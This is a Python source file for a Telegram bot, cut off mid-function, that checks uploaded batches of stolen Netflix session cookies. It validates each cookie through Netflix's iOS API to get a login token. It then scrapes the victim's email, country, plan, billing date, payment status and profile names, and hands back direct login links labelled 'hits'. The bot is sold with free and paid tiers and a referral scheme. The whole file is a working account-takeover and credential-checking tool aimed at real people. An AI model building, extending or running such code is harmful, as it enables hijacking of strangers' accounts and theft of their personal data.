import telebot
import re
import json
import urllib.parse
import os
import time
import sqlite3
import zipfile
import rarfile
from io import BytesIO
from datetime import datetime
from threading import Lock, Thread
from queue import Queue
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests
from urllib3.exceptions import InsecureRequestWarning
from http.server import BaseHTTPRequestHandler, HTTPServer

# ========================== CONFIGURATION ==========================
TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "")
OWNER_ID = 6630061272
OWNER_USERNAME = "@pifPBtrHvU"
CHANNEL_LINK = "https://t.me/+MW5y8MegLlY2MmZk"
CHAT_LINK = "https://t.me/+VuNVwBIJvA1lZjU8"
CHANNEL_ID = "@MORAYCFGS"
CHAT_ID = "@MORAYCHAT"
WEBAPP_URL = "https://ezcookiesmerger.netlify.app"

MAX_WORKERS = 120
QUEUE_SIZE = 10000
RATE_LIMIT = 120

FREE_MAX_COOKIES_PER_CHECK = 5
FREE_MAX_CHECKS_PER_DAY = 5
FREE_MAX_FILES_PER_ZIP = 5
FREE_COOLDOWN_HOURS = 10

if not TOKEN:
    raise ValueError("TELEGRAM_BOT_TOKEN is not set!")

bot = telebot.TeleBot(TOKEN, threaded=True, num_threads=20)
task_queue = Queue(maxsize=QUEUE_SIZE)
active_users = {}
active_lock = Lock()
user_last_check = {}
rate_lock = Lock()
user_state = {}

DB_FILE = "checker_bot.db"
db_lock = Lock()

def init_db():
    with sqlite3.connect(DB_FILE) as conn:
        c = conn.cursor()
        c.execute('''CREATE TABLE IF NOT EXISTS users (
            user_id INTEGER PRIMARY KEY,
            plan TEXT DEFAULT 'free',
            pro_expiry INTEGER DEFAULT 0,
            free_checks_used INTEGER DEFAULT 0,
            last_check_date TEXT DEFAULT '',
            cooldown_until INTEGER DEFAULT 0,
            referrals INTEGER DEFAULT 0,
            referred_by INTEGER DEFAULT NULL,
            joined_flag INTEGER DEFAULT 0,
            banned INTEGER DEFAULT 0,
            bonus_checks INTEGER DEFAULT 0,
            bonus_cookies INTEGER DEFAULT 0
        )''')
        for col in [("banned","INTEGER DEFAULT 0"), ("bonus_checks","INTEGER DEFAULT 0"), ("bonus_cookies","INTEGER DEFAULT 0")]:
            try:
                c.execute(f"ALTER TABLE users ADD COLUMN {col[0]} {col[1]}")
            except:
                pass
        c.execute('''CREATE TABLE IF NOT EXISTS hits (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER,
            timestamp INTEGER,
            email TEXT,
            country TEXT,
            plan TEXT,
            phone TEXT,
            pc TEXT,
            tv TEXT,
            phone_number TEXT DEFAULT 'N/A',
            payment TEXT DEFAULT 'NO',
            profiles TEXT DEFAULT 'N/A',
            next_bill TEXT DEFAULT 'N/A',
            member_since TEXT DEFAULT 'N/A'
        )''')
        for col in [
            ("phone_number", "TEXT DEFAULT 'N/A'"),
            ("payment", "TEXT DEFAULT 'NO'"),
            ("profiles", "TEXT DEFAULT 'N/A'"),
            ("next_bill", "TEXT DEFAULT 'N/A'"),
            ("member_since", "TEXT DEFAULT 'N/A'"),
        ]:
            try:
                c.execute(f"ALTER TABLE hits ADD COLUMN {col[0]} {col[1]}")
            except:
                pass
        c.execute('''CREATE INDEX IF NOT EXISTS idx_hits_user ON hits(user_id)''')
        # Fix old hits: mark as paid if plan is known
        c.execute("""
            UPDATE hits SET payment = 'YES'
            WHERE payment = 'NO'
              AND plan NOT IN ('N/A', '', 'null')
              AND plan IS NOT NULL
        """)
        conn.commit()
init_db()

rate_limit_tokens = RATE_LIMIT
rate_limit_lock = Lock()
rate_limit_last_reset = time.time()

def get_rate_limit_token():
    global rate_limit_tokens, rate_limit_last_reset
    with rate_limit_lock:
        now = time.time()
        if now - rate_limit_last_reset >= 1:
            rate_limit_tokens = RATE_LIMIT
            rate_limit_last_reset = now
        if rate_limit_tokens > 0:
            rate_limit_tokens -= 1
            return True
        return False

def get_user(user_id):
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute("SELECT plan, pro_expiry, free_checks_used, last_check_date, cooldown_until, referrals, referred_by, joined_flag, banned, bonus_checks, bonus_cookies FROM users WHERE user_id = ?", (user_id,))
            row = c.fetchone()
            if row:
                if user_id == OWNER_ID:
                    return {"plan": "pro", "pro_expiry": 9999999999, "free_checks_used": row[2],
                            "last_check_date": row[3], "cooldown_until": row[4], "referrals": row[5],
                            "referred_by": row[6], "joined_flag": row[7], "banned": 0,
                            "bonus_checks": row[9] or 0, "bonus_cookies": row[10] or 0}
                return {"plan": row[0], "pro_expiry": row[1], "free_checks_used": row[2],
                        "last_check_date": row[3], "cooldown_until": row[4], "referrals": row[5],
                        "referred_by": row[6], "joined_flag": row[7], "banned": row[8] or 0,
                        "bonus_checks": row[9] or 0, "bonus_cookies": row[10] or 0}
            else:
                plan = "pro" if user_id == OWNER_ID else "free"
                expiry = 9999999999 if user_id == OWNER_ID else 0
                joined = 1 if user_id == OWNER_ID else 0
                c.execute("INSERT INTO users (user_id, plan, pro_expiry, joined_flag) VALUES (?, ?, ?, ?)", (user_id, plan, expiry, joined))
                conn.commit()
                return {"plan": plan, "pro_expiry": expiry, "free_checks_used": 0, "last_check_date": "",
                        "cooldown_until": 0, "referrals": 0, "referred_by": None, "joined_flag": joined,
                        "banned": 0, "bonus_checks": 0, "bonus_cookies": 0}

def update_user(user_id, **kwargs):
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            for key, value in kwargs.items():
                c.execute(f"UPDATE users SET {key} = ? WHERE user_id = ?", (value, user_id))
            conn.commit()

def add_referral(referrer_id, new_user_id):
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute("UPDATE users SET referred_by = ? WHERE user_id = ?", (referrer_id, new_user_id))
            c.execute("UPDATE users SET referrals = referrals + 1 WHERE user_id = ?", (referrer_id,))
            conn.commit()
            c.execute("SELECT referrals, plan FROM users WHERE user_id = ?", (referrer_id,))
            row = c.fetchone()
            if row and row[0] >= 4 and row[1] != "pro" and referrer_id != OWNER_ID:
                new_expiry = int(time.time()) + 1800
                update_user(referrer_id, plan='pro', pro_expiry=new_expiry)
                try:
                    bot.send_message(referrer_id, "🎉 4 referrals! Upgraded to Pro for 30min!")
                except:
                    pass

def parse_duration(arg):
    arg = arg.strip().lower()
    if arg.endswith('m'):
        mins = float(arg[:-1])
        return int(mins * 60), f"{int(mins)} min"
    elif arg.endswith('h'):
        hrs = float(arg[:-1])
        return int(hrs * 3600), f"{hrs:.4g}h"
    else:
        hrs = float(arg)
        return int(hrs * 3600), f"{hrs:.4g}h"

def grant_premium(user_id, seconds, display):
    expiry = int(time.time()) + seconds
    update_user(user_id, plan='pro', pro_expiry=expiry)
    try:
        bot.send_message(user_id, f"🎉 Upgraded to Pro for {display}!")
        bot.send_message(OWNER_ID, f"✅ Premium granted to {user_id} for {display}")
    except:
        pass

def can_check(user_id):
    if user_id == OWNER_ID:
        return True, None
    user = get_user(user_id)
    if user["banned"]:
        return False, "🚫 You are banned from using this bot."
    now = int(time.time())
    today = datetime.now().strftime("%Y-%m-%d")
    if user["last_check_date"] != today:
        update_user(user_id, free_checks_used=0, last_check_date=today, cooldown_until=0)
        user["free_checks_used"] = 0
    if user["plan"] == "pro":
        if user["pro_expiry"] < now:
            update_user(user_id, plan="free", pro_expiry=0)
            user["plan"] = "free"
        else:
            return True, None
    max_checks = FREE_MAX_CHECKS_PER_DAY + user["bonus_checks"]
    if user["free_checks_used"] >= max_checks:
        return False, f"❌ Daily limit reached! ({max_checks}/day)\n💎 Upgrade: {OWNER_USERNAME}"
    return True, None

def get_max_cookies(user_id):
    user = get_user(user_id)
    if user["plan"] == "pro" or user_id == OWNER_ID:
        return 999999
    return FREE_MAX_COOKIES_PER_CHECK + user["bonus_cookies"]

def increment_check(user_id):
    if user_id == OWNER_ID:
        return
    user = get_user(user_id)
    if user["plan"] != "pro":
        update_user(user_id, free_checks_used=user["free_checks_used"] + 1)

def is_user_member(user_id):
    if user_id == OWNER_ID:
        return True
    user = get_user(user_id)
    if user.get("joined_flag", 0) == 1:
        return True
    try:
        ch_status = bot.get_chat_member(CHANNEL_ID, user_id).status
        chat_status = bot.get_chat_member(CHAT_ID, user_id).status
        allowed = ['member', 'administrator', 'creator']
        if ch_status in allowed and chat_status in allowed:
            update_user(user_id, joined_flag=1)
            return True
        elif ch_status == 'left' or chat_status == 'left' or ch_status == 'kicked' or chat_status == 'kicked':
            return False
        else:
            return True
    except:
        return True

def join_required_markup():
    markup = telebot.types.InlineKeyboardMarkup()
    markup.add(telebot.types.InlineKeyboardButton("📢 Join Channel", url=CHANNEL_LINK))
    markup.add(telebot.types.InlineKeyboardButton("💬 Join Chat", url=CHAT_LINK))
    markup.add(telebot.types.InlineKeyboardButton("✅ I've joined", callback_data="check_join"))
    return markup

@bot.callback_query_handler(func=lambda call: call.data == "check_join")
def check_join_callback(call):
    update_user(call.from_user.id, joined_flag=1)
    bot.answer_callback_query(call.id, "✅ Access granted! Send /start again.", show_alert=True)
    bot.send_message(call.message.chat.id, "✅ Access granted! Send /start.")

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
from requests.adapters import HTTPAdapter
session = requests.Session()
session.verify = False
_adapter = HTTPAdapter(pool_connections=300, pool_maxsize=600, max_retries=0)
session.mount("https://", _adapter)
session.mount("http://", _adapter)

# ========================== NETFLIX API ==========================
API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"

QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

BASE_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.context.os-version": "15.8.5",
}

def extract_cookies_from_text(text):
    cookies = []
    current = None
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        parts = line.split('\t')
        if len(parts) >= 7:
            name = parts[5]
            value = parts[6]
            try:
                value = urllib.parse.unquote(value)
            except:
                pass
            if name == 'NetflixId':
                if current:
                    cookies.append(current)
                current = {'NetflixId': value, 'SecureNetflixId': None}
            elif name == 'SecureNetflixId' and current:
                current['SecureNetflixId'] = value
    if current:
        cookies.append(current)
    if not cookies and 'NetflixId=' in text:
        for m in re.finditer(r'NetflixId=([A-Za-z0-9%&=_-]+)', text):
            v = m.group(1)
            try:
                v = urllib.parse.unquote(v)
            except:
                pass
            cookies.append({'NetflixId': v, 'SecureNetflixId': None})
    return cookies

QUERY_PARAMS_INFO = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","email"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

QUERY_PARAMS_EXTRA = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","membership"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

def check_single_cookie(cookie):
    try:
        netflix_id = cookie.get("NetflixId")
        if not netflix_id:
            return None
        cookie_string = f"NetflixId={netflix_id}"
        if cookie.get("SecureNetflixId"):
            cookie_string += f"; SecureNetflixId={cookie['SecureNetflixId']}"
        headers = dict(BASE_HEADERS)
        headers["Cookie"] = cookie_string

        while not get_rate_limit_token():
            time.sleep(0.005)

        # Step 1 — fast iOS API for nftoken
        r1 = session.get(API_URL, params=QUERY_PARAMS, headers=headers, timeout=8)
        if r1.status_code != 200:
            return None
        data = r1.json()
        token = data.get("value", {}).get("account", {}).get("token", {}).get("default", {}).get("token")
        if not token:
            return None

        email = country = plan = phone_number = next_bill = member_since = "N/A"
        payment = "NO"
        profiles = []

        # Step 2 — fetch account page via nftoken, use own session for cookie capture
        try:
            acct_headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
                "Accept-Encoding": "gzip, deflate, br",
            }
            import requests as _req
            nf_sess = _req.Session()
            # Follow redirects — Netflix sets cookies during nftoken redirect chain
            r2 = nf_sess.get(
                f"https://www.netflix.com/account?nftoken={token}",
                headers=acct_headers, timeout=10, allow_redirects=True, stream=True
            )
            # Read up to 500 KB — reactContext JSON can be deep in the page
            html = b""
            for chunk in r2.iter_content(chunk_size=32768):
                html += chunk
                if len(html) >= 500 * 1024:
                    break
            html = html.decode("utf-8", errors="ignore")
            try:
                r2.close()
            except:
                pass

            if r2.status_code == 200 and len(html) > 500:
                # ── Email (JSON) ───────────────────────────────────────────
                m = re.search(r'"emailAddress"\s*:\s*"([^"]+@[^"]+)"', html)
                if m:
                    email = m.group(1)

                # ── Country (JSON) ─────────────────────────────────────────
                for pat in [r'"countryOfSignup"\s*:\s*"([A-Z]{2,3})"',
                             r'"country"\s*:\s*"([A-Z]{2,3})"']:
                    m = re.search(pat, html)
                    if m:
                        country = m.group(1)
                        break

                # ── Plan (JSON keys first, then visible text) ─────────────
                plan_found = None
                for pat in [
                    r'"planLabel"\s*:\s*"([^"]{2,80})"',
                    r'"planName"\s*:\s*"([^"]{2,80})"',
                    r'"label"\s*:\s*"([^"]*(?:Premium|Standard|Basic|Ultra)[^"]*)"',
                ]:
                    m = re.search(pat, html, re.I)
                    if m:
                        plan_found = m.group(1).strip()
                        break
                # Visible text fallback — works even if JSON is client-rendered
                if not plan_found:
                    m = re.search(
                        r'(?:Plan|Plan\s+de\s+)?'
                        r'(Premium(?:\s+con\s+publicidad)?|Standard(?:\s+con\s+publicidad)?|'
                        r'Basic(?:o)?|Ultra|Netflix\s+(?:Premium|Standard|Basic))',
                        html, re.I
                    )
                    if m:
                        raw = m.group(1).strip()
                        if   re.search(r'premium', raw, re.I): plan_found = "Premium"
                        elif re.search(r'standard', raw, re.I): plan_found = "Standard"
                        elif re.search(r'basic',   raw, re.I): plan_found = "Basic"
                        elif re.search(r'ultra',   raw, re.I): plan_found = "Ultra"
                        else: plan_found = raw
                if plan_found:
                    plan = plan_found

                # ── Next billing date ──────────────────────────────────────
                for pat in [
                    r'"nextBillingDate"\s*:\s*"(\d{4}-\d{2}-\d{2})',
                    r'"nextBillingDate"\s*:\s*(\d{10,13})',
                ]:
                    m = re.search(pat, html)
                    if m:
                        raw_nb = m.group(1)
                        try:
                            if raw_nb.isdigit():
                                ts = int(raw_nb)
                                if ts > 1e10: ts //= 1000
                                next_bill = datetime.fromtimestamp(ts).strftime('%Y-%m-%d')
                            else:
                                next_bill = raw_nb[:10]
                        except:
                            next_bill = raw_nb[:10]
                        break

                # ── Member since ───────────────────────────────────────────
                for pat in [
                    r'"memberSince"\s*:\s*(\d{10,13})',
                    r'"memberSince"\s*:\s*"([^"]{4,30})"',
                    r'"startDate"\s*:\s*(\d{10,13})',
                ]:
                    m = re.search(pat, html)
                    if m:
                        raw_ms = m.group(1)
                        try:
                            if raw_ms.isdigit():
                                ts = int(raw_ms)
                                if ts > 1e10: ts //= 1000
                                member_since = datetime.fromtimestamp(ts).strftime('%B %Y')
                            else:
                                member_since = raw_ms
                        except:
                            member_since = raw_ms
                        break

                # ── Payment — card number / paymentMethod present ──────────
                if re.search(r'"paymentMethod"\s*:\s*\{', html):
                    payment = "YES"
                if re.search(r'"last4"\s*:\s*"\d{4}"', html):
                    payment = "YES"
                # Visible card brand (VISA / Mastercard etc.)
                if re.search(r'\b(VISA|Mastercard|MasterCard|Amex|AMEX)\b', html):
                    payment = "YES"

                # ── Profiles ───────────────────────────────────────────────
                pnames = re.findall(r'"profileName"\s*:\s*"([^"]{1,40})"', html)
                if pnames:
                    profiles = list(dict.fromkeys(pnames))

        except Exception:
            pass

        # Payment also = YES when plan or next_bill is known
        if next_bill not in ("N/A", "", None):
            payment = "YES"
        if plan not in ("N/A", "", None):
            payment = "YES"

        profiles_str = ", ".join(profiles) if profiles else "N/A"

        return {
            'link_phone': f"https://www.netflix.com/unsupported?nftoken={token}",
            'link_pc': f"https://www.netflix.com/account?nftoken={token}",
            'link_tv': f"https://www.netflix.com/tv8?nftoken={token}",
            'email': email,
            'country': country,
            'plan': plan,
            'phone_number': phone_number,
            'payment': payment,
            'profiles': profiles_str,
            'next_bill': next_bill,
            'member_since': member_since,
        }
    except:
        return None

def save_hit(user_id, h):
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute(
                "INSERT INTO hits (user_id, timestamp, email, country, plan, phone, pc, tv, phone_number, payment, profiles, next_bill, member_since) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
                (user_id, int(time.time()), h['email'], h['country'], h['plan'],
                 h['link_phone'], h['link_pc'], h['link_tv'],
                 h.get('phone_number', 'N/A'), h.get('payment', 'NO'),
                 h.get('profiles', 'N/A'), h.get('next_bill', 'N/A'), h.get('member_since', 'N/A'))
            )
            conn.commit()

def get_all_hits(user_id):
    with db_lock:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute(
                "SELECT email, country, plan, phone, pc, tv, phone_number, payment, profiles, next_bill, member_since "
                "FROM hits WHERE user_id = ? ORDER BY timestamp DESC", (user_id,)
            )
            return c.fetchall()

# ========================== QUEUE PROCESSOR ==========================
check_counter_lock = Lock()
check_counter = [0]

def process_queue():
    while True:
        try:
            task = task_queue.get()
            if task is None:
                break

            user_id, chat_id, cookies, message_id = task
            total_cookies = len(cookies)
            found = [0]
            checked = [0]
            all_hits = []
            hits_lock = Lock()
            last_edit = [time.time()]

            start_time = [time.time()]

            def update_progress():
                now = time.time()
                if now - last_edit[0] >= 1.5:
                    try:
                        elapsed = max(0.1, now - start_time[0])
                        speed = int(checked[0] / elapsed)
                        pct = int(checked[0] / total_cookies * 100) if total_cookies else 0
                        bar_filled = int(pct / 10)
                        bar = "█" * bar_filled + "░" * (10 - bar_filled)
                        bot.edit_message_text(
                            f"⚡ Checking...\n"
                            f"[{bar}] {pct}%\n"
                            f"📦 {checked[0]}/{total_cookies} | ✅ Hits: {found[0]}\n"
                            f"🚀 Speed: {speed}/s",
                            chat_id, message_id
                        )
                        last_edit[0] = now
                    except:
                        pass

            def check_and_collect(cookie):
                result = check_single_cookie(cookie)
                checked[0] += 1
                if result:
                    found[0] += 1
                    save_hit(user_id, result)
                    with hits_lock:
                        all_hits.append(result)
                update_progress()
                return result

            with ThreadPoolExecutor(max_workers=min(MAX_WORKERS, total_cookies)) as executor:
                futures = [executor.submit(check_and_collect, cookie) for cookie in cookies]
                for future in as_completed(futures):
                    try:
                        future.result()
                    except:
                        pass

            increment_check(user_id)

            with active_lock:
                if user_id in active_users:
                    del active_users[user_id]

            try:
                bot.edit_message_text(
                    f"✅ Done! {found[0]}/{total_cookies} valid.\nSending hits file...",
                    chat_id, message_id
                )
            except:
                pass

            if all_hits:
                with check_counter_lock:
                    check_counter[0] += 1
                    c_num = check_counter[0]

                import io
                lines = []
                lines.append(f"👑 OWNER: {OWNER_USERNAME}\n")
                lines.append("=" * 60 + "\n")
                lines.append(f"📊 TOTAL WORKING HITS: {len(all_hits)}\n")
                lines.append("=" * 60 + "\n\n")
                for i, h in enumerate(all_hits, 1):
                    lines.extend(_fmt_row(i, h))
                content_bytes = "".join(lines).encode('utf-8')

                sent = False
                for attempt in range(3):
                    try:
                        buf = io.BytesIO(content_bytes)
                        buf.name = f"hits_check_{c_num}.txt"
                        bot.send_document(
                            chat_id, buf,
                            caption=f"✅ CHECK #{c_num}: {len(all_hits)} working accounts found!"
                        )
                        sent = True
                        break
                    except Exception as e:
                        print(f"[hits send attempt {attempt+1}] Error: {e}")
                        time.sleep(2)

                if not sent:
                    try:
                        bot.send_message(chat_id,
                            f"✅ Check #{c_num} done!\n"
                            f"📊 Hits: {len(all_hits)}\n"
                            f"Use /hits to download your results."
                        )
                    except Exception as e:
                        print(f"[hits fallback] Error: {e}")
            else:
                try:
                    bot.edit_message_text(
                        f"❌ No valid Netflix accounts found.\n({total_cookies} checked)",
                        chat_id, message_id
                    )
                except:
                    pass

        except Exception as e:
            print(f"Queue worker error: {e}")
            time.sleep(1)

for _ in range(12):
    t = Thread(target=process_queue, daemon=True)
    t.start()

# ========================== BOT UI ==========================
def main_menu_markup():
    markup = telebot.types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        telebot.types.InlineKeyboardButton("🎬 Select Checker", callback_data="select_service"),
        telebot.types.InlineKeyboardButton("📊 My Stats", callback_data="my_stats"),
        telebot.types.InlineKeyboardButton("👥 Referrals", callback_data="referrals"),
        telebot.types.InlineKeyboardButton("💎 Plans & Pricing", callback_data="show_plans"),
        telebot.types.InlineKeyboardButton("🍪 Open Collector", callback_data="open_collector")
    )
    return markup

def service_menu_markup():
    markup = telebot.types.InlineKeyboardMarkup()
    markup.add(telebot.types.InlineKeyboardButton("📺 Netflix", callback_data="service_netflix"))
    markup.add(telebot.types.InlineKeyboardButton("🔙 Back", callback_data="back_to_main"))
    return markup

def simple_back_markup():
    markup = telebot.types.InlineKeyboardMarkup()
    markup.add(telebot.types.InlineKeyboardButton("🔙 Back to Menu", callback_data="back_to_main"))
    return markup

def plans_markup():
    markup = telebot.types.InlineKeyboardMarkup()
    markup.add(telebot.types.InlineKeyboardButton("🔙 Back to Menu", callback_data="back_to_main"))
    return markup

def cancel_markup():
    markup = telebot.types.InlineKeyboardMarkup()
    markup.add(telebot.types.InlineKeyboardButton("🍪 Open Cookie Collector", web_app=telebot.types.WebAppInfo(url=WEBAPP_URL)))
    markup.add(telebot.types.InlineKeyboardButton("❌ Cancel", callback_data="back_to_main"))
    return markup

@bot.message_handler(commands=['start'])
def start(message):
    user_id = message.chat.id
    if len(message.text.split()) > 1 and message.text.split()[1].startswith("ref_"):
        try:
            ref_id = int(message.text.split()[1].split("_")[1])
            if ref_id != user_id and ref_id != OWNER_ID:
                add_referral(ref_id, user_id)
                bot.send_message(user_id, "🎉 You were referred!")
        except:
            pass
    if user_id != OWNER_ID and not is_user_member(user_id):
        bot.send_message(user_id, f"🔐 **Access Restricted**\n\nJoin:\n📢 {CHANNEL_LINK}\n💬 {CHAT_LINK}",
                         reply_markup=join_required_markup(), parse_mode="Markdown")
        return
    user = get_user(user_id)
    plan_emoji = "👑" if user_id == OWNER_ID else ("⭐️" if user["plan"] == "pro" else "🆓")
    plan_display = "PRO (permanent)" if user_id == OWNER_ID else user["plan"].upper()
    user_state.pop(user_id, None)
    bot.send_message(user_id,
        f"**🎬 Netflix Cookie Manager**\n\n{plan_emoji} Plan: **{plan_display}**\n\nChoose an option below.\n\n👤 Owner: {OWNER_USERNAME}",
        reply_markup=main_menu_markup(), parse_mode="Markdown")

@bot.message_handler(commands=['premium'])
def premium_command(message):
    if message.chat.id != OWNER_ID:
        return
    args = message.text.split()
    if len(args) != 3:
        bot.reply_to(message, "Usage:\n/premium <user_id> <time>\n\nExamples:\n/premium 123456 30m\n/premium 123456 2h\n/premium 123456 1.5h")
        return
    try:
        seconds, display = parse_duration(args[2])
        grant_premium(int(args[1]), seconds, display)
        bot.reply_to(message, f"✅ Premium granted to {args[1]} for {display}.")
    except Exception as e:
        bot.reply_to(message, f"❌ Invalid. Use: /premium <user_id> <time>\nExample: /premium 123456 30m\nError: {e}")

@bot.message_handler(commands=['revoke'])
def revoke_command(message):
    if message.chat.id != OWNER_ID:
        return
    args = message.text.split()
    if len(args) != 2:
        bot.reply_to(message, "Usage: /revoke <user_id>")
        return
    try:
        uid = int(args[1])
        update_user(uid, plan='free', pro_expiry=0)
        try:
            bot.send_message(uid, "❌ Your Pro access has been revoked.")
        except:
            pass
        bot.reply_to(message, f"✅ Premium revoked from {uid}.")
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {e}")

@bot.message_handler(commands=['states'])
def states_command(message):
    user_id = message.chat.id
    user = get_user(user_id)
    today = datetime.now().strftime("%Y-%m-%d")
    used = user["free_checks_used"] if user["last_check_date"] == today else 0
    if user_id == OWNER_ID:
        text = "**👑 Owner Status**\nPlan: **PRO (permanent)**"
    elif user["plan"] == "pro":
        expiry = datetime.fromtimestamp(user["pro_expiry"]).strftime('%Y-%m-%d %H:%M:%S') if user["pro_expiry"] > 0 else "Never"
        text = f"**⭐️ Premium**\nPRO - Expires: {expiry}"
    else:
        remaining = max(0, FREE_MAX_CHECKS_PER_DAY - used)
        text = f"**🆓 Free Plan**\n• {FREE_MAX_COOKIES_PER_CHECK} cookies/check\n• {FREE_MAX_CHECKS_PER_DAY} checks/day\n• Used: {used}/{FREE_MAX_CHECKS_PER_DAY}\n• Remaining: {remaining}\n\n💎 Upgrade: {OWNER_USERNAME}"
    bot.reply_to(message, text, parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: True)
def callback_handler(call):
    user_id = call.from_user.id
    bot.answer_callback_query(call.id)

    if call.data == "select_service":
        bot.edit_message_text("🎬 **Select Checker:**", call.message.chat.id, call.message.message_id,
                              reply_markup=service_menu_markup(), parse_mode="Markdown")

    elif call.data == "service_netflix":
        user_state[user_id] = "awaiting_netflix_file"
        bot.edit_message_text(
            "📺 **Netflix Checker**\n\n"
            "📁 Send your cookie file — supported formats:\n\n"
            "📄 `.txt` — single file with cookies\n"
            "🗜️ `.zip` — archive with multiple .txt files\n"
            "📦 `.rar` — WinRAR archive with .txt files\n\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "💡 **How to send a RAR:**\n"
            "1️⃣ Open Telegram on PC\n"
            "2️⃣ Click 📎 (attach)\n"
            "3️⃣ Choose **File** (not Photo)\n"
            "4️⃣ Select your `.rar` file → Send\n\n"
            "⚡ Bot will auto-extract and start checking!",
            call.message.chat.id, call.message.message_id,
            reply_markup=cancel_markup(), parse_mode="Markdown"
        )

    elif call.data == "my_stats":
        user = get_user(user_id)
        today = datetime.now().strftime("%Y-%m-%d")
        used = user["free_checks_used"] if user["last_check_date"] == today else 0
        if user_id == OWNER_ID:
            plan_text = "👑 Owner Pro"
            limit_text = "Unlimited"
        elif user["plan"] == "pro":
            expiry = datetime.fromtimestamp(user["pro_expiry"]).strftime('%Y-%m-%d %H:%M')
            plan_text = f"⭐️ Pro (expires {expiry})"
            limit_text = "Unlimited"
        else:
            remaining = max(0, FREE_MAX_CHECKS_PER_DAY - used)
            plan_text = "🆓 Free"
            limit_text = f"Used: {used}/{FREE_MAX_CHECKS_PER_DAY}\nRemaining: {remaining}"
        text = f"**📊 Your Statistics**\n\nPlan: {plan_text}\n{limit_text}\nReferrals: {user['referrals']}"
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id,
                              reply_markup=simple_back_markup(), parse_mode="Markdown")

    elif call.data == "referrals":
        user = get_user(user_id)
        link = f"https://t.me/{bot.get_me().username}?start=ref_{user_id}"
        text = f"**👥 Referral Program**\n\nShare: `{link}`\n\n4 friends = 30 min Pro\nYour referrals: {user['referrals']}"
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id,
